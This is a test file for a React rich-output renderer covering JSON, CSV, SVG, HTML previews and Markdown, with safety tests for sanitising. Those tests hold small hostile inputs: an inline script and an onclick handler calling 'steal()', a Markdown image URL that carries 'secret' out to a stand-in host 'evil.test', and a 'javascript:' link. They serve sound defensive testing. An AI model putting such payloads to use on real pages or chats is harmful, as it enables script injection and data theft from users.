// SPDX-FileCopyrightText: 2026 AOT Technologies
// SPDX-License-Identifier: Apache-2.0
import { cleanup, render, screen } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { afterEach, describe, expect, it } from 'vitest';
import { RichBlock, RichOutput } from './RichBlock';
import Markdown from './Markdown';
import { RICH_MAX_CHARS } from './safety';

// vitest globals are off, so RTL's auto-cleanup isn't registered.
afterEach(cleanup);

describe('RichBlock', () => {
  it('shows JSON as a tree, a table for records, and the raw text', async () => {
    render(<RichBlock lang="json" code='[{"id": 1, "name": "Ada"}, {"id": 2, "name": "Linus"}]' />);
    expect(screen.getByLabelText('JSON tree')).toHaveTextContent('"Ada"');
    await userEvent.click(screen.getByRole('tab', { name: 'Table' }));
    expect(screen.getByRole('columnheader', { name: 'name' })).toBeInTheDocument();
    expect(screen.getByRole('cell', { name: 'Linus' })).toBeInTheDocument();
    await userEvent.click(screen.getByRole('tab', { name: 'Raw' }));
    expect(screen.getByLabelText('Code')).toHaveTextContent('"name": "Ada"');
  });
  it('previews HTML in a fully sandboxed iframe', () => {
    render(<RichBlock lang="html" code="<h1>Hi</h1>" />);
    const frame = screen.getByTitle('HTML preview');
    expect(frame).toHaveAttribute('sandbox', '');
    expect(frame.getAttribute('srcdoc')).toContain("default-src 'none'");
  });
  it('renders SVG through an image, CSV as a table', () => {
    const { unmount } = render(<RichBlock lang="svg" code='<svg xmlns="http://www.w3.org/2000/svg"></svg>' />);
    expect(screen.getByAltText('SVG preview').getAttribute('src')).toMatch(/^data:image\/svg\+xml/);
    unmount();
    render(<RichBlock lang="csv" code={'city,temp\nParis,14'} />);
    expect(screen.getByRole('cell', { name: 'Paris' })).toBeInTheDocument();
  });
  it('keeps other languages as plain code', () => {
    render(<RichBlock lang="python" code="print(1)" />);
    expect(screen.queryByRole('tab')).toBeNull();
    expect(screen.getByText('print(1)')).toBeInTheDocument();
  });
});

describe('RichOutput', () => {
  it('shows a tool result object as JSON with its title', () => {
    render(<RichOutput title="Output" output={{ ok: true, items: [{ id: 'a' }] }} />);
    expect(screen.getByText('Output')).toBeInTheDocument();
    expect(screen.getByRole('tab', { name: 'Table' })).toBeInTheDocument();
  });
});

describe('safety', () => {
  it('opens risky HTML on Raw with what was found, and previews it sanitised', async () => {
    render(<RichBlock lang="html" code={'<p onclick="steal()">Hi</p><script>steal()</script>'} />);
    expect(screen.getByText('This HTML contains active code')).toBeInTheDocument();
    expect(screen.getByRole('tab', { name: 'Raw' })).toHaveAttribute('aria-selected', 'true');
    await userEvent.click(screen.getByRole('tab', { name: 'Preview' }));
    const doc = screen.getByTitle('HTML preview').getAttribute('srcdoc') ?? '';
    expect(doc).toContain('<p>Hi</p>');
    expect(doc).not.toMatch(/steal|onclick|<script/);
  });
  it('previews clean HTML straight away, with no warning', () => {
    render(<RichBlock lang="html" code="<b>bold</b>" />);
    expect(screen.queryByText(/contains active code/)).toBeNull();
    expect(screen.getByRole('tab', { name: 'Preview' })).toHaveAttribute('aria-selected', 'true');
  });
  it('never parses content past the size limit', () => {
    render(<RichBlock lang="json" code={`[${'1,'.repeat(RICH_MAX_CHARS / 2)}1]`} />);
    expect(screen.queryByRole('tab')).toBeNull();
    expect(screen.getByText(/Too large to format safely/)).toBeInTheDocument();
  });
  it('stops expanding JSON nested too deep', () => {
    let deep: unknown = 1;
    for (let i = 0; i < 60; i++) deep = { d: deep };
    render(<RichOutput title="Output" output={deep} />);
    expect(screen.getByText(/nested too deep to show here/)).toBeInTheDocument();
  });
  it('blocks remote Markdown images and says when the address carries data', () => {
    render(<Markdown text={'![logo](https://cdn.test/logo.png) ![x](https://evil.test/p.png?d=secret)'} />);
    expect(screen.queryByRole('img')).toBeNull();
    expect(screen.getByText('Image from cdn.test not loaded: logo')).toBeInTheDocument();
    expect(screen.getByText('Blocked an image from evil.test whose address carries data')).toBeInTheDocument();
  });
  it('keeps javascript: links out of rendered Markdown', () => {
    render(<Markdown text={'[click](javascript:alert(1))'} />);
    expect(document.querySelector('a[href^="javascript"]')).toBeNull();
  });
});
